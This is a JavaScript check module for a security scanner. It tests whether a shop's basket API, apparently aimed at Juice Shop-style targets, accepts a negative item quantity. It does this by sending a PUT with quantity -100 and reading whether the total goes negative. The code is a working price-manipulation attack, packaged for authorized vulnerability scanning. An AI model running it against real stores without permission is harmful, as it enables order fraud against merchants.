'use strict';

/**
 * The quantity field that accepts a negative number.
 *
 * A basket line of -100 units turns a payable total into a credit. The check is
 * a PUT of one field on the line the scan already owns, then a re-read of the
 * basket total: three requests and no guessing.
 *
 * Intrusive by definition - it writes to the basket.
 */

module.exports = {
  id: 'negative-quantity',
  name: 'Basket quantity accepts a negative value',
  category: 'Logic',
  severity: 'High',
  description: 'Reads the basket, sends one PUT to a basket line with a negative quantity and re-reads the total. A negative line that the API accepts and a total that drops below zero is the price-manipulation primitive.',
  tags: ['business-logic', 'ecommerce', 'price', 'juice-shop'],
  intrusive: true,
  params: [
    { name: 'basketPath', label: 'Basket path', default: '/rest/basket/1' },
    { name: 'itemTemplate', label: 'Basket item path', default: '/api/BasketItems/{id}', help: '{id} is the first item id found in the basket body' },
    { name: 'quantity', label: 'Quantity to send', type: 'number', default: -100 },
  ],
  async run(ctx) {
    const basketPath = String(ctx.params.basketPath || '/rest/basket/1');
    const itemTemplate = String(ctx.params.itemTemplate || '/api/BasketItems/{id}');
    const quantity = Number(ctx.params.quantity ?? -100);

    const basket = await ctx.http(basketPath);
    if (!basket.ok) { ctx.log(`basket read failed: ${basket.error}`); return; }
    const body = String(basket.body || '');
    /* Prefer the line id the API names explicitly. A bare "id" in the basket body
       is the basket's own id on most implementations, and editing that path is a
       different (and usually 404) request. Only fall back to a bare id when it
       sits inside an items array. */
    const itemIds = [];
    try {
      const json = JSON.parse(body);
      const root = json.data || json;
      const lines = root.Products || root.BasketItems || root.products || root.items || [];
      for (const line of Array.isArray(lines) ? lines : []) {
        const id = Number(line.BasketItemId ?? line.basketItemId ?? line.id);
        if (Number.isFinite(id) && id > 0) itemIds.push(id);
      }
    } catch (_) { /* not JSON: fall back to the regex below */ }
    if (!itemIds.length) {
      for (const match of body.matchAll(/"BasketItemId"\s*:\s*(\d+)/g)) {
        const id = Number(match[1]);
        if (Number.isFinite(id) && id > 0) itemIds.push(id);
      }
    }
    if (!itemIds.length) {
      ctx.log('no basket line id in the basket body; the scan may not own a session, or the basket is empty');
      return;
    }
    const itemId = itemIds[0];
    const itemPath = itemTemplate.replace('{id}', String(itemId));
    ctx.log(`basket ${basket.status} · ${body.length} B · using item id ${itemId}`);

    const put = await ctx.http(itemPath, { method: 'PUT', body: { quantity }, headers: { 'Content-Type': 'application/json' } });
    if (!put.ok) { ctx.log(`PUT failed: ${put.error}`); return; }
    ctx.log(`PUT ${itemPath} quantity=${quantity} → ${put.status} · ${String(put.body || '').slice(0, 160)}`);

    const after = await ctx.http(basketPath);
    const afterBody = String(after.body || '');
    const totalMatch = /"total(?:Price)?"\s*:\s*"?(-?\d+(?:\.\d+)?)/i.exec(afterBody);
    const totalAfter = totalMatch ? Number(totalMatch[1]) : null;
    ctx.log(`total after: ${totalAfter === null ? 'not readable' : totalAfter}`);

    const accepted = put.status >= 200 && put.status < 300;
    if (!accepted) {
      ctx.log(`the API refused the negative quantity with ${put.status}`);
      return;
    }
    ctx.finding({
      severity: totalAfter !== null && totalAfter < 0 ? 'High' : 'Med',
      title: 'Basket line accepts a negative quantity',
      endpoint: put.url || itemPath,
      confidence: 'confirmed',
      evidence: {
        itemId,
        quantity,
        putStatus: put.status,
        putBody: String(put.body || '').slice(0, 300),
        totalAfter,
        basketLength: afterBody.length,
      },
      note: totalAfter !== null && totalAfter < 0
        ? 'The basket total went negative: the order becomes a credit.'
        : 'The quantity was accepted; confirm the total moves in the operator UI before reporting impact.',
    });
  },
};
